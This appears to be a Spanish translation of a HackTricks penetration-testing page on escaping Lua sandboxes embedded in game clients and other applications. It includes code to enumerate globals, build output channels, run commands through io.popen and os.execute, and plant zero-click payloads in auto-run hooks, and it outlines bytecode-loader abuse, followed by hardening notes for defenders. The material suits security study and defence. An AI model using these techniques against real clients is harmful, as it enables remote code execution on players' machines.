# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Eludir sandboxes de Lua (VM integradas, clientes de juegos)

{{#include ../../../banners/hacktricks-training.md}}

Esta página reúne técnicas prácticas para enumerar y escapar de «sandboxes» de Lua integrados en aplicaciones (en particular, clientes de juegos, complementos o motores de scripting dentro de aplicaciones). Muchos motores exponen un entorno de Lua restringido, pero dejan accesibles funciones globales potentes que permiten ejecutar comandos arbitrarios o incluso corromper la memoria nativa cuando se exponen cargadores de bytecode.

Conceptos clave:
- Trata la VM como un entorno desconocido: enumera _G y descubre qué primitivas peligrosas están al alcance.
- Cuando stdout/print está bloqueado, aprovecha cualquier canal de interfaz/IPC de la VM como destino de salida para observar los resultados.
- Si io/os está expuesto, a menudo puedes ejecutar comandos directamente (io.popen, os.execute).
- Si load/loadstring/loadfile está expuesto, ejecutar bytecode de Lua manipulado puede vulnerar la seguridad de la memoria en algunas versiones (los verificadores de ≤5.1 se pueden eludir; 5.2 eliminó el verificador), lo que permite una explotación avanzada.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>Enumerar el entorno aislado

- Volcar el entorno global para inventariar las tablas/funciones accesibles:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- Si print() no está disponible, reutiliza los canales de la VM. Ejemplo de una VM de scripting para viviendas de un MMO, donde la salida del chat solo funciona después de una llamada de sonido; lo siguiente crea una función de salida fiable:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

Adapta este patrón a tu objetivo: cualquier cuadro de texto, notificación emergente, registrador o callback de interfaz que acepte cadenas puede servir como stdout para el reconocimiento.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>Ejecución directa de comandos si io/os está expuesto

Si el sandbox aún expone las bibliotecas estándar io u os, probablemente puedes ejecutar comandos de inmediato:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- La ejecución se produce dentro del proceso del cliente; muchas capas antitrampas/antidepuración que bloquean depuradores externos no impedirán la creación de procesos dentro de la VM.
- Comprueba también: package.loadlib (carga arbitraria de DLL/.so), require con módulos nativos, ffi de LuaJIT (si está presente) y la biblioteca debug (puede elevar los privilegios dentro de la VM).

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>Activadores de clic cero mediante callbacks de ejecución automática

Si la aplicación anfitriona envía scripts a los clientes y la VM expone hooks de ejecución automática (p. ej., OnInit/OnLoad/OnEnter), coloca allí tu payload para comprometer el cliente sin interacción en cuanto se cargue el script:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

Cualquier callback equivalente (OnLoad, OnEnter, etc.) permite generalizar esta técnica cuando los scripts se transmiten y ejecutan automáticamente en el cliente.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>Primitivas peligrosas que conviene buscar durante el reconocimiento

Durante la enumeración de _G, busca específicamente:
- io, os: io.popen, os.execute, operaciones de archivos, acceso al entorno.
- load, loadstring, loadfile, dofile: ejecutan código fuente o bytecode; permiten cargar bytecode no confiable.
- package, package.loadlib, require: carga de bibliotecas dinámicas y superficie de módulos.
- depurar: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo y hooks.
- Solo LuaJIT: ffi.cdef, ffi.load para llamar directamente al código nativo.

Ejemplos de uso mínimos (si están disponibles):

La API del cargador de Lua cambió entre versiones: en Lua 5.1, `load` lee de una función lectora y `loadstring` lee de una cadena; `load` de Lua 5.2 acepta una cadena o una función lectora, y `loadstring` está obsoleta, pues es su equivalente.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>Escalada opcional: abuso de los cargadores de bytecode de Lua

Cuando load/loadstring/loadfile están disponibles, pero io/os están restringidos, la ejecución de bytecode de Lua manipulado puede dar lugar a la divulgación de memoria y a primitivas de corrupción. Datos clave:
- Lua ≤ 5.1 incluía un verificador de bytecode que tiene vulnerabilidades conocidas.<sup>[[4]](#references)</sup>
- Lua 5.2 eliminó por completo el verificador (la postura oficial: las aplicaciones simplemente deberían rechazar los fragmentos precompilados), lo que amplía la superficie de ataque si no se prohíbe cargar bytecode.<sup>[[2]](#references)[[3]](#references)</sup>
- Los flujos de trabajo suelen consistir en filtrar punteros mediante la salida en la máquina virtual, manipular bytecode para crear confusiones de tipos (por ejemplo, alrededor de FORLOOP u otros opcodes) y luego pasar a lectura/escritura arbitrarias o a la ejecución de código nativo.<sup>[[2]](#references)[[4]](#references)</sup>

Esta vía depende del motor y la versión, y requiere ingeniería inversa. Consulta las referencias para profundizar en el tema y ver primitivas de explotación y ejemplos de gadgets en juegos.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>Notas de detección y refuerzo de seguridad (para defensores)

- Lado del servidor: rechazar o reescribir los scripts de usuario; permitir únicamente API seguras; eliminar io, os, load/loadstring/loadfile/dofile, package.loadlib, debug y ffi, o vincularlos a valores vacíos.
- Lado del cliente: ejecutar Lua con un _ENV mínimo, prohibir la carga de bytecode, volver a introducir un verificador estricto de bytecode o comprobaciones de firma y bloquear la creación de procesos desde el proceso cliente.
- Telemetría: generar una alerta si gameclient crea un proceso secundario poco después de cargar un script; correlacionar con eventos de interfaz de usuario, chat y scripts.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Esta casa está encantada: una vulnerabilidad RCE de hace una década en el cliente de AION (con máquina virtual de Lua para viviendas)](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Análisis de bytecode: desentrañando los fallos de seguridad de Lua en Factorio](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): debate sobre la eliminación del verificador de bytecode](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Explotación del bytecode de Lua 5.1 (gist con notas y métodos para eludir el verificador)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Manual de referencia de Lua 5.1](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Manual de referencia de Lua 5.2](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
